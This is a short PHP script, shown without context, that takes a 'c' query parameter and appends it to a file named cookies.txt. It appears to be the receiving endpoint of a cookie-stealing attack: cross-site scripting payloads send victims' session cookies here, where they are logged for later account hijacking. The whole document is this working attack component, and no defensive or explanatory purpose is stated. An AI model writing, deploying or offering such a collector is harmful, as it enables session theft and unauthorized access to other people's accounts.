<?php
$cookies = $_GET['c'];
$file = fopen('cookies.txt', 'a');
fwrite($file, $cookies . "\n");
fclose($file);
?>
